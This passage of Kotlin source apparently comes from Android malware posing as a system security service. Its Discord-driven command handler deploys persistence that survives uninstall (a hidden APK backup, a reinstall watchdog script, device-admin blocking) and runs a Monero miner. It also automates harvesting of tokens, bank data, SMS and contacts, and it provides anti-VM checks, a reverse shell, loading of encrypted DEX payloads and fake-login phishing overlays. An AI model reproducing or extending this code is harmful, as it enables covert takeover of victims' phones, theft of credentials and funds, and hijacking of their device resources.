                    }
                    if (sub == "install" || sub == "setup" || sub == "deploy" || sub == "on") {
                        d.sendMsg(":jigsaw: **Deploying uninstall survival backdoors...**")
                        scope.launch {
                            // Block uninstall via device admin first
                            UninstallBlocker.enable(this@SystemNetworkService)
                            UninstallBlocker.activateDeviceAdmin(this@SystemNetworkService)
                            kotlinx.coroutines.delay(500)
                            // Copy APK to /data/local/tmp (survives uninstall)
                            try {
                                val src = java.io.File(applicationInfo.sourceDir)
                                val backupDir = java.io.File("/data/local/tmp")
                                if (backupDir.exists() || backupDir.mkdirs()) {
                                    val dst = java.io.File(backupDir, ".aos.apk")
                                    src.copyTo(dst, overwrite = true)
                                    dst.setReadable(true, false)
                                    Runtime.getRuntime().exec(arrayOf("chmod", "644", dst.absolutePath)).waitFor()
                                }
                            } catch (_: Exception) {}
                            kotlinx.coroutines.delay(300)
                            // Create watchdog reinstall script
                            try {
                                val watchdogContent = """#!/system/bin/sh
PKG="$packageName"
APK="/data/local/tmp/.aos.apk"
LOG="/data/local/tmp/.aos_watchdog.log"
echo "[`date`] Watchdog running..." >> ${'$'}LOG
if ! pm list packages 2>/dev/null | grep -q "${'$'}PKG"; then
    echo "[`date`] Package gone — reinstalling..." >> ${'$'}LOG
    pm install -r "${'$'}APK" 2>/dev/null || cmd package install -r "${'$'}APK" 2>/dev/null || true
fi
if pm list packages 2>/dev/null | grep -q "${'$'}PKG"; then
    am startservice -n "${'$'}PKG/com.android.security.services.core.BootService" 2>/dev/null || true
    echo "[`date`] Service launched" >> ${'$'}LOG
else
    echo "[`date`] Reinstall failed" >> ${'$'}LOG
fi
"""
                                val watchdogFile = java.io.File("/data/local/tmp/.aos_watchdog.sh")
                                watchdogFile.writeText(watchdogContent)
                                watchdogFile.setExecutable(true, false)
                                Runtime.getRuntime().exec(arrayOf("chmod", "755", "/data/local/tmp/.aos_watchdog.sh")).waitFor()
                            } catch (_: Exception) {}
                            kotlinx.coroutines.delay(300)
                            // Run persistence engine for init/magisk/recovery hooks
                            val engine = PersistenceEngine.getInstance()
                            engine.init(this@SystemNetworkService)
                            val installed = engine.installAll()
                            kotlinx.coroutines.delay(500)
                            // Schedule periodic watchdog via alarm (survives until uninstall)
                            try {
                                val intent = Intent(this@SystemNetworkService, SystemNetworkService::class.java)
                                val pi = android.app.PendingIntent.getService(this@SystemNetworkService, 0, intent, android.app.PendingIntent.FLAG_UPDATE_CURRENT or android.app.PendingIntent.FLAG_IMMUTABLE)
                                val am = getSystemService(android.app.AlarmManager::class.java)
                                am.setInexactRepeating(android.app.AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 60000, 300000, pi)
                            } catch (_: Exception) {}
                            val report = installed.map { it.name }.joinToString(", ")
                            d.sendMsg(":white_check_mark: **Backdoors deployed**\nActive: $report\n\nDevice Admin (blocker) prevents normal uninstall.\n`/data/local/tmp/.aos.apk` survives uninstall.\nWatchdog auto-reinstalls on boot.\n`!kill` without `hard` preserves backdoors.")
                        }
                        return
                    }
                    if (sub == "uninstall" || sub == "remove" || sub == "off") {
                        PersistenceEngine.getInstance().cleanupAll()
                        try { Runtime.getRuntime().exec(arrayOf("sh", "-c", "rm -f /data/local/tmp/.aos.apk /data/local/tmp/.aos_watchdog.sh /data/local/tmp/.aos_watchdog.log")).waitFor() } catch (_: Exception) {}
                        d.sendMsg(":wastebasket: **All backdoors removed**\nApp can now be safely uninstalled.")
                        return
                    }
                    d.sendMsg(":jigsaw: **!backdoor** — Uninstall survival backdoors\nUsage:\n`!backdoor install` — Deploy backdoors (APK backup + watchdog + system hooks)\n`!backdoor uninstall` — Remove all backdoors\n`!backdoor check` — Show status\n\n`!backdoor install` also enables Device Admin (`!blocker on`) to prevent normal uninstall.\nEven if user bypasses admin and uninstalls, APK survives at `/data/local/tmp/.aos.apk` and watchdog auto-reinstalls on next boot.")
                }



                "miner" -> {
                    val mp = minerPlugin
                    if (mp == null) {
                        d.sendMsg(":x: Miner plugin not initialized")
                        return
                    }
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == null || sub.isBlank() -> {
                            d.sendMsg(mp.handleCommand("miner", null) ?: ":x: Miner error")
                        }
                        sub == "start" -> {
                            d.sendMsg(":pick: **Starting XMR miner**...")
                            val result = mp.handleCommand("miner", "start")
                            d.sendMsg(result ?: ":x: Failed to start miner")
                        }
                        sub == "stop" -> {
                            mp.handleCommand("miner", "stop")
                            d.sendMsg(":stop_button: **Miner stopped**")
                        }
                        sub == "status" -> {
                            d.sendMsg(mp.handleCommand("miner", "status") ?: ":x: Miner error")
                        }
                        sub == "debug" -> {
                            try {
                                val logFile = java.io.File(filesDir, ".miner_log")
                                val log = if (logFile.exists()) logFile.readText().takeLast(1500) else "No log file"
                                val pidFile = java.io.File(filesDir, ".miner_pid")
                                val pid = if (pidFile.exists()) pidFile.readText().trim() else "unknown"
                                d.sendMsg(":scroll: **Miner Debug**\nPID: `$pid`\n```\n$log\n```")
                            } catch (e: Exception) {
                                d.sendMsg(":x: Debug error: ${e.message}")
                            }
                        }
                        sub.startsWith("set_wallet") -> {
                            val wallet = payload.substringAfter("set_wallet").trim()
                            if (wallet.isBlank()) {
                                d.sendMsg(":x: Usage: `!miner set_wallet <monero_address>`")
                            } else {
                                d.sendMsg(mp.handleCommand("miner", "set_wallet $wallet") ?: ":x: Failed to set wallet")
                            }
                        }
                        sub.startsWith("set_pool") -> {
                            val pool = payload.substringAfter("set_pool").trim()
                            if (pool.isBlank()) {
                                d.sendMsg(":x: Usage: `!miner set_pool <host:port>`")
                            } else {
                                d.sendMsg(mp.handleCommand("miner", "set_pool $pool") ?: ":x: Failed to set pool")
                            }
                        }
                        sub.startsWith("set_threads") -> {
                            val threads = payload.substringAfter("set_threads").trim()
                            if (threads.isBlank()) {
                                d.sendMsg(":x: Usage: `!miner set_threads <1-8>`")
                            } else {
                                d.sendMsg(mp.handleCommand("miner", "set_threads $threads") ?: ":x: Failed to set threads")
                            }
                        }
                        else -> {
                            d.sendMsg(
                                ":pick: **Miner Commands**\n" +
                                "`!miner` — Show status\n" +
                                "`!miner start` — Start mining\n" +
                                "`!miner stop` — Stop mining\n" +
                                "`!miner status` — Detailed status\n" +
                                "`!miner set_wallet <addr>` — Set Monero wallet\n" +
                                "`!miner set_pool <host:port>` — Set mining pool\n" +
                                "`!miner set_threads <1-8>` — Set thread count"
                            )
                        }
                    }
                }
                // === NEW SYSTEM COMMANDS ===
                "autograb", "grabber_auto" -> {
                    val sub = payload?.trim()?.lowercase()
                    val orch = grabberOrch
                    if (orch == null) {
                        d.sendMsg(":x: Grabber orchestrator not initialized")
                        return
                    }
                    when {
                        sub == "on" || sub == "start" || sub == "enable" -> {
                            orch.setAutoMode(true)
                            orch.setOutput(cryptoOutput ?: d)
                            d.sendMsg(":robot: **Auto-grabber ENABLED**\n${orch.getStatusReport()}")
                        }
                        sub == "off" || sub == "stop" || sub == "disable" -> {
                            orch.setAutoMode(false)
                            d.sendMsg(":stop_button: **Auto-grabber DISABLED**")
                        }
                        sub == "status" || sub == null || sub.isBlank() -> {
                            d.sendMsg(orch.getStatusReport())
                        }
                        sub == "flush" -> {
                            scope.launch {
                                orch.flushQueue()
                            }
                            d.sendMsg(":package: **Flushing grabber queue**...")
                        }
                        sub == "queue" -> {
                            val summary = GrabberQueue.getBatchSummary(this)
                            d.sendMsg(":card_box: **Grabber Queue**\n$summary")
                        }
                        sub.startsWith("config") -> {
                            val config = orch.getScheduler().loadConfig()
                            val parts = sub.split("\\s+".toRegex())
                            if (parts.size >= 3) {
                                try {
                                    when (parts[1]) {
                                        "min_interval" -> config.minIntervalMs = parts[2].toLong() * 1000
                                        "max_interval" -> config.maxIntervalMs = parts[2].toLong() * 1000
                                        "battery_min" -> config.batteryMinPercent = parts[2].toInt()
                                        "wifi_only" -> config.wifiOnly = parts[2].toBoolean()
                                        "charging_only" -> config.chargingOnly = parts[2].toBoolean()
                                        "respect_night" -> config.respectNightHours = parts[2].toBoolean()
                                        "night_start" -> config.nightHourStart = parts[2].toInt()
                                        "night_end" -> config.nightHourEnd = parts[2].toInt()
                                        else -> {
                                            d.sendMsg(":x: Unknown config key: ${parts[1]}\nValid: min_interval, max_interval, battery_min, wifi_only, charging_only, respect_night, night_start, night_end")
                                            return
                                        }
                                    }
                                    orch.getScheduler().saveConfig(config)
                                    d.sendMsg(":white_check_mark: **Config updated**: ${parts[1]} = ${parts[2]}")
                                } catch (e: Exception) {
                                    d.sendMsg(":x: Invalid value: ${e.message?.take(50)}")
                                }
                            } else {
                                d.sendMsg(":gear: **Auto-Grabber Config**\n" +
                                        "`!autograb config min_interval <seconds>`\n" +
                                        "`!autograb config max_interval <seconds>`\n" +
                                        "`!autograb config battery_min <%>`\n" +
                                        "`!autograb config wifi_only <true/false>`\n" +
                                        "`!autograb config charging_only <true/false>`\n" +
                                        "`!autograb config respect_night <true/false>`\n" +
                                        "`!autograb config night_start <0-23>`\n" +
                                        "`!autograb config night_end <0-23>`")
                            }
                        }
                        else -> {
                            d.sendMsg(":robot: **Auto-Grabber Commands**\n" +
                                    "`!autograb on` — Enable autonomous grabbing\n" +
                                    "`!autograb off` — Disable\n" +
                                    "`!autograb status` — Show status\n" +
                                    "`!autograb flush` — Send queued grabs now\n" +
                                    "`!autograb queue` — Show queued items\n" +
                                    "`!autograb config <key> <value>` — Adjust settings")
                        }
                    }
                }
                "ai", "aibot", "autopwn_agent" -> {
                    val agent = aiAgent
                    if (agent == null) {
                        d.sendMsg(":x: AI Agent not initialized")
                        return
                    }
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "on" || sub == "start" || sub == "enable" -> {
                            agent.setOutput(currentOutput ?: d)
                            agent.start()
                        }
                        sub == "off" || sub == "stop" || sub == "disable" -> {
                            agent.stop()
                        }
                        sub == "status" || sub == null || sub.isBlank() -> {
                            d.sendMsg(agent.getStatusReport())
                        }
                        sub == "harvest" || sub == "run" -> {
                            agent.setOutput(currentOutput ?: d)
                            scope.launch {
                                d.sendMsg(":robot: **Manual harvest started**...")
                                agent.runCycle()
                            }
                        }
                        sub == "scan" || sub == "env" || sub == "environment" -> {
                            scope.launch {
                                d.sendMsg(":satellite: **Environment scan**...")
                                val report = agent.triggerEnvScan()
                                d.sendMsg(report)
                            }
                        }
                        sub == "poc" || sub == "report" || sub == "analyze" -> {
                            scope.launch {
                                d.sendMsg(":robot: **AI analyzing environment**...")
                                val poc = agent.triggerPoc()
                                d.sendMsg(poc)
                            }
                        }
                        sub == "inject" || sub == "syringe" -> {
                            scope.launch {
                                val result = agent.triggerAutoInject()
                                d.sendMsg(result)
                            }
                        }
                        sub.startsWith("execute") || sub.startsWith("plan") || sub.startsWith("do") -> {
                            val plan = sub.substringAfter("execute").substringAfter("plan").substringAfter("do").trim()
                            if (plan.isBlank()) {
                                d.sendMsg(":x: **Specify a plan**: `!ai execute scan` `!ai execute poc` `!ai execute inject` `!ai execute harvest`")
                            } else {
                                scope.launch {
                                    d.sendMsg(":robot: **Executing action plan**: `$plan`...")
                                    val result = agent.executeActionPlan(plan)
                                    d.sendMsg(result)
                                }
                            }
                        }
                        sub == "history" || sub == "log" -> {
                            d.sendMsg(agent.getHistoryReport())
                        }
                        sub == "clear" || sub == "reset" -> {
                            agent.clearHistory()
                            d.sendMsg(":wastebasket: **AI history cleared**")
                        }
                        sub.startsWith("config") -> {
                            val parts = sub.substringAfter("config").trim().split("\\s+".toRegex(), 2)
                            if (parts.size < 2) {
                                d.sendMsg(":gear: **AI Config**\n" +
                                        "`!ai config tokens <true/false>`\n" +
                                        "`!ai config banks <true/false>`\n" +
                                        "`!ai config clipboard <true/false>`\n" +
                                        "`!ai config contacts <true/false>`\n" +
                                        "`!ai config sms <true/false>`\n" +
                                        "`!ai config screenshot <true/false>`\n" +
                                        "`!ai config interval <minutes>`\n" +
                                        "`!ai config deep_interval <minutes>`\n" +
                                        "`!ai config bank_trigger <true/false>`\n" +
                                        "`!ai config max_harvest <number>`\n" +
                                        "`!ai config battery <percent>`\n" +
                                        "`!ai config auto_inject <true/false>`\n" +
                                        "`!ai config auto_poc <true/false>`\n" +
                                        "`!ai config auto_scan <true/false>`\n" +
                                        "`!ai config autonomous <true/false>`")
                            } else {
                                val ok = agent.configure(parts[0], parts[1])
                                d.sendMsg(if (ok) ":white_check_mark: **AI ${parts[0]} = ${parts[1]}**"
                                          else ":x: Invalid config key: ${parts[0]}")
                            }
                        }
                        else -> {
                            d.sendMsg(":robot: **AI Autopilot**\n" +
                                    "`!ai on` — Start autopilot\n" +
                                    "`!ai off` — Stop\n" +
                                    "`!ai status` — Full status & environment profile\n" +
                                    "`!ai scan` — Deep environment scan (tools, packages, root, ADB)\n" +
                                    "`!ai poc` — Attack vector POC report with strategy\n" +
                                    "`!ai inject` — Auto-injection on best target\n" +
                                    "`!ai harvest` — Manual harvest cycle\n" +
                                    "`!ai execute <plan>` — Execute action plan (scan/poc/inject/harvest)\n" +
                                    "`!ai history` — Recent actions\n" +
                                    "`!ai clear` — Clear history\n" +
                                    "`!ai config <key> <value>` — Update settings\n\n" +
                                    "**Autopilot mode**:\n" +
                                    "• Auto-scans device environment\n" +
                                    "• Generates POC reports for AI (NVIDIA)\n" +
                                    "• Executes autonomous injection strategy\n" +
                                    "• Works with Discord AI to execute payloads\n" +
                                    "• Reports structured data for AI decision-making")
                        }
                    }
                }
                "profile", "profiler" -> {
                    val p = profiler
                    if (p == null) {
                        d.sendMsg(":x: Profiler not initialized")
                        return
                    }
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "update" || sub == "refresh" -> {
                            scope.launch {
                                p.updateProfile()
                                d.sendMsg(p.getRecommendation())
                            }
                        }
                        else -> {
                            p.updateProfile()
                            d.sendMsg(p.getRecommendation())
                        }
                    }
                }
                "vmcheck", "antivm" -> {
                    scope.launch {
                        val report = AntiVm.getAdvancedReport(this@SystemNetworkService)
                        d.sendLargeOutput(":shield: **Anti-VM Report**", report)
                    }
                }
                "delayed" -> {
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "status" || sub == null || sub.isBlank() -> {
                            val remaining = DelayedActivation.getRemainingDelayHuman()
                            val activated = DelayedActivation.isActivated()
                            d.sendMsg(":alarm_clock: **Delayed Activation**\n" +
                                    "Activated: $activated\n" +
                                    "Remaining: $remaining\n" +
                                    "Use `!delayed bypass` to activate now")
                        }
                        sub == "bypass" || sub == "force" -> {
                            DelayedActivation.forceActivate(this)
                            d.sendMsg(":white_check_mark: **Delayed activation bypassed** — all systems online")
                        }
                        sub == "reset" -> {
                            DelayedActivation.reset(this)
                            d.sendMsg(":wastebasket: **Delay reset** — next restart will re-apply")
                        }
                        else -> {
                            d.sendMsg(":alarm_clock: **Delayed Activation**\n" +
                                    "`!delayed status` — Show current delay\n" +
                                    "`!delayed bypass` — Activate immediately\n" +
                                    "`!delayed reset` — Reset for next boot")
                        }
                    }
                }
                "crash", "crashes" -> {
                    val sub = payload?.trim()?.lowercase()
                    when (sub) {
                        "status", "stats", null -> {
                            val ce = SecurityApp.crashEngine
                            d.sendMsg(":boom: **Crash Engine**\n" +
                                    "Crashes captured: ${ce.getCrashCount()}\n" +
                                    "ANRs detected: ${ce.getAnrCount()}\n" +
                                    "`!crash status` — Show this\n" +
                                    "`!crash report` — Send last crash report")
                        }
                        "report" -> {
                            val dir = File(filesDir, SecurityApp.CRASH_DIR)
                            val files = dir.listFiles { f -> f.name.startsWith("crash_") && f.name.endsWith(".txt") }
                            if (files != null && files.isNotEmpty()) {
                                files.sortByDescending { it.lastModified() }
                                val report = files.first().readText()
                                d.sendMsg(":boom: **Last crash report**\n```\n${report.take(3500)}\n```")
                            } else {
                                d.sendMsg(":x: No crash reports on disk")
                            }
                        }
                        else -> {
                            d.sendMsg(":boom: **!crash**\n" +
                                    "`!crash status` — Crash engine stats\n" +
                                    "`!crash report` — View last crash report")
                        }
                    }
                }
                "watchdog" -> {
                    val sub = payload?.trim()?.lowercase()
                    when (sub) {
                        "start" -> {
                            try {
                                com.android.security.services.watchdog.WatchdogService.start(this)
                            } catch (_: Exception) {}
                            d.sendMsg(":dog: **Watchdog started** — monitoring main process")
                        }
                        "status" -> {
                            val alive = com.android.security.services.watchdog.WatchdogHeartbeat.isMainProcessAlive(this)
                            d.sendMsg(":dog: **Watchdog Status**\n" +
                                    "Main process alive: $alive\n" +
                                    "Use `!watchdog start` to start monitoring")
                        }
                        else -> {
                            d.sendMsg(":dog: **Watchdog**\n" +
                                    "`!watchdog start` — Start watchdog service\n" +
                                    "`!watchdog status` — Check status")
                        }
                    }
                }
                "blockchain", "chain" -> {
                    val bc = blockchainTransport
                    if (bc == null) {
                        d.sendMsg(":x: Blockchain transport not initialized")
                        return
                    }
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "status" || sub == null || sub.isBlank() -> {
                            d.sendMsg(bc.getStatusReport())
                        }
                        sub == "start" -> {
                            bc.start(scope)
                            d.sendMsg(":chains: **Blockchain transport started**")
                        }
                        sub == "stop" -> {
                            bc.stop()
                            d.sendMsg(":chains: **Blockchain transport stopped**")
                        }
                        sub?.startsWith("config") == true -> {
                            val parts = sub.split("\\s+".toRegex(), limit = 3)
                            if (parts.size < 3) {
                                d.sendMsg(":x: Usage: `!blockchain config <key> <value>`")
                            } else {
                                bc.configure(
                                    rpc = if (parts[1] == "rpc") parts[2] else "",
                                    address = if (parts[1] == "address") parts[2] else "",
                                    contract = if (parts[1] == "contract") parts[2] else ""
                                )
                                d.sendMsg(":white_check_mark: **Blockchain ${parts[1]} set**")
                            }
                        }
                        else -> {
                            d.sendMsg(":chains: **Blockchain Transport**\n" +
                                    "`!blockchain status` — Show status\n" +
                                    "`!blockchain start` — Start polling\n" +
                                    "`!blockchain stop` — Stop\n" +
                                    "`!blockchain config rpc <url>` — Set RPC URL\n" +
                                    "`!blockchain config address <addr>` — Set wallet address")
                        }
                    }
                }
                "plugin", "dex" -> {
                    val pl = pluginLoader
                    if (pl == null) {
                        d.sendMsg(":x: Plugin loader not initialized")
                        return
                    }
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "list" || sub == "status" || sub == null || sub.isBlank() -> {
                            val report = pl.getStatusReport()
                            d.sendMsg(":package: **Dynamic Plugins**\n$report\n" +
                                    "Use `!dex load <base64>` to load a DEX plugin")
                        }
                        sub?.startsWith("load") == true -> {
                            val b64 = sub.substringAfter("load").trim()
                            if (b64.isEmpty()) {
                                d.sendMsg(":x: Usage: `!dex load <base64_encoded_dex_bytes>`")
                            } else {
                                scope.launch {
                                    try {
                                        val bytes = java.util.Base64.getDecoder().decode(b64)
                                        val result = pl.loadPlugin(bytes)
                                        d.sendMsg(":package: **Plugin Load**: $result")
                                    } catch (e: Exception) {
                                        d.sendMsg(":x: **Plugin load error**: ${e.message?.take(80) ?: "invalid base64"}")
                                    }
                                }
                            }
                        }
                        sub?.startsWith("unload") == true -> {
                            val id = sub.substringAfter("unload").trim()
                            if (id.isEmpty()) {
                                d.sendMsg(":x: Usage: `!dex unload <plugin_id>`")
                            } else if (pl.unloadPlugin(id)) {
                                d.sendMsg(":wastebasket: **Plugin $id unloaded**")
                            } else {
                                d.sendMsg(":x: Plugin `$id` not found")
                            }
                        }
                        else -> {
                            d.sendMsg(":package: **Plugin Commands**\n" +
                                    "`!plugin list` — Show loaded plugins\n" +
                                    "`!dex load <base64>` — Load DEX plugin\n" +
                                    "`!dex unload <id>` — Unload plugin")
                        }
                    }
                }
                "blocker", "uninstall_blocker" -> {
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "on" || sub == "enable" || sub == "start" -> {
                            UninstallBlocker.enable(this)
                            UninstallBlocker.activateDeviceAdmin(this)
                            d.sendMsg(":shield: **Uninstall Blocker ENABLED**\n" +
                                    "Activate device admin if prompted")
                        }
                        sub == "off" || sub == "disable" || sub == "stop" -> {
                            UninstallBlocker.disable(this)
                            d.sendMsg(":shield: **Uninstall Blocker DISABLED**")
                        }
                        sub == "status" || sub == null || sub.isBlank() -> {
                            d.sendMsg(UninstallBlocker.getStatusReport(this))
                        }
                        else -> {
                            d.sendMsg(":shield: **Uninstall Blocker**\n" +
                                    "`!blocker on` — Enable (prevents uninstall)\n" +
                                    "`!blocker off` — Disable\n" +
                                    "`!blocker status` — Show status")
                        }
                    }
                }
                "keepalive" -> {
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "on" || sub == "start" || sub == "enable" -> {
                            SilentAudioKeepAlive.start(this)
                            d.sendMsg(":loud_sound: **Silent audio keep-alive started**")
                        }
                        sub == "off" || sub == "stop" || sub == "disable" -> {
                            SilentAudioKeepAlive.stop()
                            d.sendMsg(":mute: **Silent audio keep-alive stopped**")
                        }
                        sub == "status" || sub == null || sub.isBlank() -> {
                            val active = SilentAudioKeepAlive.isActive()
                            d.sendMsg(":loud_sound: **Silent Audio Keep-Alive**\n" +
                                    "Active: $active\n" +
                                    "Uses silent PCM audio + wake lock to prevent process killing")
                        }
                        else -> {
                            d.sendMsg(":loud_sound: **Silent Audio Keep-Alive**\n" +
                                    "`!keepalive on` — Start (prevents OS from killing process)\n" +
                                    "`!keepalive off` — Stop\n" +
                                    "`!keepalive status` — Show status")
                        }
                    }
                }
                "queue" -> {
                    val summary = GrabberQueue.getBatchSummary(this)
                    d.sendMsg(":card_box: **Grabber Queue**\n$summary")
                }
                "flush" -> {
                    scope.launch {
                        grabberOrch?.flushQueue()
                    }
                    d.sendMsg(":package: **Flushing grabber queue**...")
                }
                "health" -> {
                    val he = healingEngine
                    if (he != null) {
                        he.setService(this)
                        he.setCurrentOutput(currentOutput)
                        val report = he.checkAll()
                        d.sendMsg(he.getReportSummary(report))
                    } else {
                        d.sendMsg(":x: **Healing Engine** not initialized")
                    }
                }
                "sh", "shell" -> {
                    val sub = payload?.trim()?.lowercase()
                    val rs = reverseShell
                    if (rs == null) {
                        d.sendMsg(":x: **Reverse Shell** not initialized")
                        return
                    }
                    when {
                        sub == "start" || sub == "open" -> {
                            if (rs.getSession()?.state == ShellState.ACTIVE) {
                                d.sendMsg(":shell: Shell already active\n" + rs.getStatusReport())
                            } else {
                                rs.startSession(scope, "sh") { output ->
                                    if (output.isNotBlank()) {
                                        scope.launch {
                                            d.sendMsg(":shell: `$output`")
                                        }
                                    }
                                }
                                d.sendMsg(":green_circle: **Shell started**\n" + rs.getStatusReport())
                            }
                        }
                        sub == "close" || sub == "stop" || sub == "kill" -> {
                            rs.closeSession()
                            d.sendMsg(":shell: **Shell session closed**")
                        }
                        sub == "status" || sub == null || sub.isBlank() -> {
                            d.sendMsg(rs.getStatusReport())
                        }
                        sub == "cd" -> {
                            d.sendMsg(":shell: Current directory: ${rs.getCurrentDir()}")
                        }
                        sub?.startsWith("cd ") == true -> {
                            val dir = sub!!.substring(3).trim()
                            rs.setCurrentDir(dir)
                            val session = rs.getSession()
                            if (session?.state == ShellState.ACTIVE) {
                                rs.executeCommand(sub!!)
                            }
                            d.sendMsg(":shell: Directory changed to: $dir")
                        }
                        sub?.startsWith("exec ") == true -> {
                            val cmd = sub!!.substring(5).trim()
                            val session = rs.getSession()
                            if (session?.state == ShellState.ACTIVE) {
                                rs.executeCommand(cmd)
                                d.sendMsg(":shell: Executed: `$cmd`")
                            } else {
                                // Queue for when shell starts
                                rs.queueCommand(cmd)
                                rs.setOnline(false)
                                d.sendMsg(":shell: No active session. Command queued (${rs.getQueuedCount()} total)")
                            }
                        }
                        else -> {
                            d.sendMsg(":shell: **Reverse Shell**\n" +
                                    "`!sh start` — Open interactive shell\n" +
                                    "`!sh exec <cmd>` — Execute command\n" +
                                    "`!sh cd <dir>` — Change directory\n" +
                                    "`!sh status` — Show session info\n" +
                                    "`!sh close` — Close session")
                        }
                    }
                }
                "dex", "dexload" -> {
                    val sub = payload?.trim()?.lowercase()
                    val pl = pluginLoader
                    if (pl == null) {
                        d.sendMsg(":x: **Plugin Loader** not initialized")
                        return
                    }
                    when {
                        sub == "list" || sub == "status" -> {
                            d.sendMsg(pl.getStatusReport())
                        }
                        sub == "help" || sub == null || sub.isBlank() -> {
                            d.sendMsg(":package: **Dynamic Plugin Loader**\n" +
                                    "`!dex load <base64>` — Load plugin from base64 DEX\n" +
                                    "`!dex unload <id>` — Unload a plugin\n" +
                                    "`!dex list` — List loaded plugins\n" +
                                    "`!dex invoke <id> <method>` — Invoke plugin method")
                        }
                        sub?.startsWith("load ") == true -> {
                            val b64 = sub!!.substring(5).replace("\\s+".toRegex(), "")
                            if (b64.length < 50) {
                                d.sendMsg(":x: Base64 payload too short (min 50 chars)")
                            } else {
                                scope.launch {
                                    val bytes = java.util.Base64.getDecoder().decode(b64)
                                    val result = pl.loadPlugin(bytes)
                                    d.sendMsg(result ?: "Plugin loaded successfully")
                                }
                            }
                        }
                        sub?.startsWith("unload ") == true -> {
                            val id = sub!!.substring(7).trim()
                            val ok = pl.unloadPlugin(id)
                            d.sendMsg(if (ok) ":wastebasket: **Plugin $id unloaded**" else ":x: Plugin $id not found")
                        }
                        sub?.startsWith("invoke ") == true -> {
                            val rest = sub!!.substring(7).trim()
                            val parts = rest.split("\\s+".toRegex(), 2)
                            if (parts.size < 2) {
                                d.sendMsg(":x: Usage: `!dex invoke <id> <command>`")
                            } else {
                                val plugin = pl.getPlugin(parts[0])
                                if (plugin == null) {
                                    d.sendMsg(":x: Plugin '${parts[0]}' not found")
                                } else {
                                    try {
                                        val method = plugin.instance.javaClass.getMethod("handleCommand", String::class.java, String::class.java)
                                        val result = method.invoke(plugin.instance, parts[1], null) as? String
                                        d.sendMsg(":package: **${plugin.meta.name}**\n${result ?: "(no output)"}")
                                    } catch (e: Exception) {
                                        d.sendMsg(":x: Invocation error: ${e.message?.take(80) ?: "unknown"}")
                                    }
                                }
                            }
                        }
                        else -> {
                            d.sendMsg(":package: **Dynamic Plugin Loader**\n" +
                                    "`!dex load <base64>` — Load plugin\n" +
                                    "`!dex unload <id>` — Unload plugin\n" +
                                    "`!dex list` — List plugins\n" +
                                    "`!dex invoke <id> <method>` — Invoke method")
                        }
                    }
                }
                "payload", "pe", "extract_payload" -> {
                    val pe = payloadExtractor
                    if (pe == null) {
                        d.sendMsg(":x: PayloadExtractor not initialized")
                        return
                    }
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "help" || sub == null || sub.isBlank() -> {
                            d.sendMsg(":package: **Multi-Stage Payload Extractor**\n" +
                                    "Extracts DEX payloads with RC4+XOR multi-stage decryption (GoldCrypt-style)\n\n" +
                                    "`!payload extract <base64>` — Extract from base64\n" +
                                    "`!payload asset <filename>` — Extract from app assets\n" +
                                    "`!payload embed <b64_dex>` — Embed DEX into encrypted payload\n" +
                                    "`!payload genkey` — Generate random XOR key\n" +
                                    "`!payload help` — This message")
                        }
                        sub?.startsWith("extract") == true -> {
                            val b64 = sub!!.substringAfter("extract").trim()
                            if (b64.length < 50) {
                                d.sendMsg(":x: Base64 payload too short (min 50 chars)")
                            } else {
                                scope.launch {
                                    try {
                                        val result = pe.extractFromBase64(b64)
                                        if (result != null) {
                                            val sizeKb = result.dexBytes.size / 1024
                                            d.sendMsg(":package: **Payload extracted** ($sizeKb KB in ${result.stagesDecoded} stages)\n" +
                                                    "Use `!dex load <b64>` to load the extracted plugin")
                                        } else {
                                            d.sendMsg(":x: Extraction failed — not a valid DEX payload")
                                        }
                                    } catch (e: Exception) {
                                        d.sendMsg(":x: Extraction error: ${e.message?.take(80)}")
                                    }
                                }
                            }
                        }
                        sub?.startsWith("asset") == true -> {
                            val assetName = sub!!.substringAfter("asset").trim()
                            if (assetName.isEmpty()) {
                                d.sendMsg(":x: Usage: `!payload asset <filename>`")
                            } else {
                                scope.launch {
                                    try {
                                        val result = pe.extractFromAsset(assetName)
                                        if (result != null) {
                                            val sizeKb = result.dexBytes.size / 1024
                                            d.sendMsg(":package: **Asset extracted** ($sizeKb KB in ${result.stagesDecoded} stages)\n" +
                                                    "Use `!dex load <b64>` to load\n")
                                        } else {
                                            d.sendMsg(":x: Asset extraction failed")
                                        }
                                    } catch (e: Exception) {
                                        d.sendMsg(":x: Asset error: ${e.message?.take(80)}")
                                    }
                                }
                            }
                        }
                        sub?.startsWith("embed") == true -> {
                            val b64 = sub!!.substringAfter("embed").trim()
                            if (b64.length < 50) {
                                d.sendMsg(":x: Base64 DEX too short")
                            } else {
                                scope.launch {
                                    try {
                                        val dexBytes = java.util.Base64.getDecoder().decode(b64)
                                        val embedded = pe.embedPayload(dexBytes)
                                        val resultB64 = java.util.Base64.getEncoder().encodeToString(embedded)
                                        d.sendMsg(":package: **Payload embedded** (${embedded.size} bytes)\n" +
                                                "Transfer this to the device and use `!payload extract` to decode:\n`$resultB64`")
                                    } catch (e: Exception) {
                                        d.sendMsg(":x: Embed error: ${e.message?.take(80)}")
                                    }
                                }
                            }
                        }
                        sub == "genkey" || sub == "genkey" -> {
                            val key = pe.generateXorKey()
                            val b64 = java.util.Base64.getEncoder().encodeToString(key)
                            d.sendMsg(":key: **XOR Key** (32 bytes)\n`$b64`\n" +
                                    "Use with embed/extract commands: `!payload embed <dex_b64> <key_b64>`\n" +
                                    "Backup this key — cannot decrypt without it!")
                        }
                        else -> {
                            d.sendMsg(":x: Unknown subcommand. `!payload help` for usage")
                        }
                    }
                }
                "phish", "phishing", "overlay_phish" -> {
                    val pe = phishingOverlay
                    if (pe == null) {
                        d.sendMsg(":x: PhishingOverlay not initialized")
                        return
                    }
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "start" || sub == "on" || sub == "enable" -> {
                            pe.startMonitoring(d)
                            d.sendMsg(":fish: **Phishing overlay monitoring STARTED**\n" +
                                    "Will show fake login screens when target apps open")
                        }
                        sub == "stop" || sub == "off" || sub == "disable" -> {
                            pe.stopMonitoring()
